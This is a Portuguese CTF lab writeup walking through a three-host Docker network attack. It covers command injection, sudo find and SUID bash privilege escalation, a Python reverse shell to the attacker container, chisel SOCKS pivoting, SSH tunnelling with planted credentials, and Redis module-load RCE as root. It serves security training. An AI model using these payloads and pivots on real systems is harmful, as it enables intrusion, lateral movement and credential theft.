# MoveForward — WRITEUP (solução completa)

> ⚠️ **SPOILER.** Tente resolver antes de ler. Todos os comandos rodam de dentro
> do container `attacker` (`docker compose exec attacker bash`), salvo indicação.

## Reconhecimento

Do attacker você só alcança o web01 (resolve pelo nome `web01` na rede dmz):

```bash
ping -c1 web01
curl -s http://web01/ | head
```

app02 e db03 não respondem — estão em redes que o attacker não enxerga.
Esse é o ponto do lab: você vai ter que atravessar o web01.

---

## Etapa 1 — RCE + privesc para root no web01 (user.txt + root.txt)

### 1a. RCE via command injection

O campo `host` do NetTools cai direto no shell (`ping -c1 <host>`). Injete comandos:

```bash
curl -s -G http://web01/ --data-urlencode "host=127.0.0.1; id"
```

→ `uid=33(www-data)`. Você tem execução de código como usuário sem privilégio.
Esse foothold já te dá a **flag de user** (fica no home da `www-data`, `/var/www`):

```bash
curl -s -G http://web01/ --data-urlencode "host=; cat /var/www/user.txt"
# -> CTF{rce_foothold_as_www_data}
```

A **flag de root**, porém, ainda **não** está acessível:

```bash
curl -s -G http://web01/ --data-urlencode "host=; cat /root/root.txt"
# -> Permission denied
```

Enumere o ambiente e as pistas plantadas:

```bash
curl -s -G http://web01/ --data-urlencode "host=; ip -o addr; getent hosts app02.internal"
curl -s -G http://web01/ --data-urlencode "host=; cat /var/www/html/.config/db.php"
curl -s -G http://web01/ --data-urlencode "host=; cat /var/www/.bash_history"
```

O `db.php` e o histórico avisam: as credenciais foram movidas para o vault do
root, e sugerem rodar `sudo -l`.

### 1b. Privilege escalation (GTFOBins)

Veja o que o `www-data` pode rodar como root:

```bash
curl -s -G http://web01/ --data-urlencode "host=; sudo -n -l"
```

```
User www-data may run the following commands on web01:
    (ALL) NOPASSWD: /usr/bin/find
```

`find` com sudo é um vetor clássico do **GTFOBins**
(https://gtfobins.github.io/gtfobins/find/#sudo). Num shell interativo você
vira root direto:

```bash
sudo find . -exec /bin/bash \; -quit
# id -> uid=0(root)
```

Mesmo no shell cego dá pra ler o vault em um tiro só, usando o `-exec` como root.
A flag de root fica em `/root/root.txt`; as credenciais do jump-host, em
`/root/vault/credentials.txt`:

```bash
curl -s -G http://web01/ --data-urlencode \
  "host=; sudo -n find /etc/hostname -exec cat /root/root.txt /root/vault/credentials.txt \;"
```

> `CTF{r00t_via_sudo_find_gtf0b1ns}`

O `credentials.txt` entrega o jump-host:

```
host = app02.internal   user = deploy   pass = Deploy@2023!infra
note = db03 only listens on localhost. Tunnel through app02.
```

### Shell interativo (recomendado antes do privesc)

A injeção te dá um shell cego, comando a comando. Vale trocar por um reverse
shell e fazer upgrade de TTY — o web01 tem `python3` instalado pra isso.

No attacker, suba um listener:

```bash
nc -lvnp 4444
```

Via RCE, dispare um reverse shell em Python de volta pro attacker:

```bash
curl -s -G http://web01/ --data-urlencode \
  "host=; setsid python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"attacker\",4444));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call([\"/bin/sh\"])' &"
```

No listener caiu um `/bin/sh` (mas `tty` diz *not a tty*). Faça o upgrade:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# depois, para TAB/setas/Ctrl-C: Ctrl-Z, e no attacker:
stty raw -echo; fg
# e dentro da sessao:
export TERM=xterm
```

Agora `tty` mostra `/dev/pts/0` e você tem um terminal utilizável.

---

## Etapa 2 — pivot para a rede interna + lateral para o app02 (user.txt + root.txt)

O app02 está na rede `internal`, invisível do attacker. Use o web01 como pivot.
Há um `chisel` pré-posicionado no web01 (`/usr/local/bin/chisel`).

**No attacker** — suba o servidor chisel em modo reverse:

```bash
chisel server -p 9999 --reverse &
```

**Via RCE no web01** — dispare o cliente chisel de volta para o attacker,
criando um SOCKS reverso (o web01 resolve o nome `attacker` na dmz):

```bash
curl -s -G http://web01/ --data-urlencode \
  "host=; setsid /usr/local/bin/chisel client attacker:9999 R:socks >/tmp/c.log 2>&1 &"
```

Agora o attacker tem um SOCKS5 em `127.0.0.1:1080` que entra na rede interna.
O proxychains já está configurado para essa porta. Varra o app02 **através do
pivot** — o SSH não está na 22:

```bash
proxychains4 nmap -sT -Pn -p 22,2222 -n app02.internal
# 22/tcp   closed
# 2222/tcp open      <- sshd mudou de porta
```

Pivote por SSH até o app02, na **porta 2222**:

```bash
proxychains4 sshpass -p 'Deploy@2023!infra' \
  ssh -p 2222 -o StrictHostKeyChecking=no deploy@app02.internal
```

Dentro do app02, como `deploy`, você já pega a flag de user:

```bash
cat ~/user.txt
```

> `CTF{lateral_movement_reused_creds}`

### Privesc no app02 (GTFOBins, SUID)

A flag de root e as dicas do próximo salto estão em `/root/` — fora do seu
alcance como `deploy`. Procure binários com SUID:

```bash
find / -perm -4000 -type f 2>/dev/null
# -> /bin/bash tem o bit SUID
```

`bash` com SUID é um vetor do **GTFOBins**
(https://gtfobins.github.io/gtfobins/bash/#suid): `-p` preserva o euid root.

```bash
bash -p
id          # uid=1000(deploy) euid=0(root)
cat /root/root.txt      # flag de root
cat /root/NOTES.txt     # dicas do próximo salto
```

> `CTF{r00t_via_suid_bash_gtf0b1ns}`

O `NOTES.txt` (enxuto) revela: **dbadmin / R3dis!backup#2023** no
`db03.restricted`, e `local redis :6379`.

---

## Etapa 3 — chegar no db03 + privesc via Redis (user.txt + root.txt)

O db03 só é alcançável pelo app02 (rede `restricted`). Encadeie os túneis para
chegar no SSH do db03.

**Terminal B** — leve o SSH do db03 (porta 22) até o attacker, passando pelo app02:

```bash
proxychains4 sshpass -p 'Deploy@2023!infra' \
  ssh -p 2222 -o StrictHostKeyChecking=no -N \
  -L 2223:db03.restricted:22 deploy@app02.internal
```

Agora `attacker:2223` → `db03:22` (o app02 escuta SSH na 2222; o `2223` é só o
listener local no attacker). Deixe aberto.

**Terminal C** — entre no db03 como `dbadmin`:

```bash
sshpass -p 'R3dis!backup#2023' \
  ssh -o StrictHostKeyChecking=no -p 2223 dbadmin@127.0.0.1
```

Você é `dbadmin` (não-root). Pegue a flag de user no seu home:

```bash
cat ~/user.txt
# -> CTF{foothold_db03_leaked_creds}
```

A flag de root está em `/root/root.txt`. Enumere os serviços locais — há um
**Redis em `127.0.0.1:6379`, sem senha e como root**:

```bash
ss -ltnp | grep 6379
redis-cli ping            # PONG, sem pedir senha
```

### Privesc via Redis module-load RCE → root

Com o Redis como root e `MODULE LOAD` habilitado, carregue um módulo malicioso
que adiciona um comando `system.exec` — execução de comando direta como root.
O fonte do módulo já está no box (`~/redis-rce/`), com `gcc` e o
`redismodule.h` fixado no Redis 7.0.15; é só compilar:

```bash
cd ~/redis-rce
make                                   # gera module.so
redis-cli module load "$PWD/module.so"
redis-cli system.exec "id"             # uid=0(root)
redis-cli system.exec "cat /root/root.txt"
```

> `CTF{redis_m0dule_load_rce_as_r00t}`

(O Redis 7 bloqueia `MODULE LOAD` por padrão; aqui o conf tem o misconfig
`enable-module-command yes`, que é o que torna o RCE possível. Para um shell
root persistente: `redis-cli system.exec "cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash"` e depois `/tmp/rootbash -p`.)

---

## Resumo da cadeia

```
attacker ──http──► web01 (RCE www-data=user ──privesc GTFOBins──► root)   # user.txt + root.txt
attacker ◄─SOCKS reverso (chisel)─ web01            # entra na rede internal
attacker ──scan via pivot──► app02:2222             # sshd fora da 22
attacker ──proxychains ssh -p 2222──► app02 (deploy=user ──SUID bash──► root + creds db03)   # user.txt + root.txt
attacker ──ssh -L 2223──► app02 ──► db03:22         # chain ate o SSH do db03
attacker ──ssh dbadmin@db03──► (dbadmin=user; Redis root loopback ──MODULE LOAD RCE──► root)   # user.txt + root.txt
```

## Variante avançada (one-liner com ProxyJump)

Em vez dos terminais B+C, um shell interativo em `dbadmin@db03` num comando só,
encadeando ProxyCommand sob proxychains (depois rode o exploit do Redis):

```bash
proxychains4 sshpass -p 'R3dis!backup#2023' ssh -o StrictHostKeyChecking=no \
  -o ProxyCommand="sshpass -p 'Deploy@2023!infra' ssh -p 2222 -o StrictHostKeyChecking=no -W %h:%p deploy@app02.internal" \
  dbadmin@db03.restricted
```

## Técnicas treinadas

- Command injection → RCE
- Privilege escalation GTFOBins: `sudo`/`find` (web01) e SUID `bash -p` (app02)
- Redis RCE: module-load (`system.exec`) num Redis root sem auth no loopback (db03)
- Reuso de credenciais / movimentação lateral por SSH
- Descoberta de serviço em porta não-padrão (sshd na 2222) via scan pelo pivot
- Pivot com SOCKS reverso (chisel) + proxychains
- `ssh -L` e encadeamento de túneis para alcançar um host interno isolado
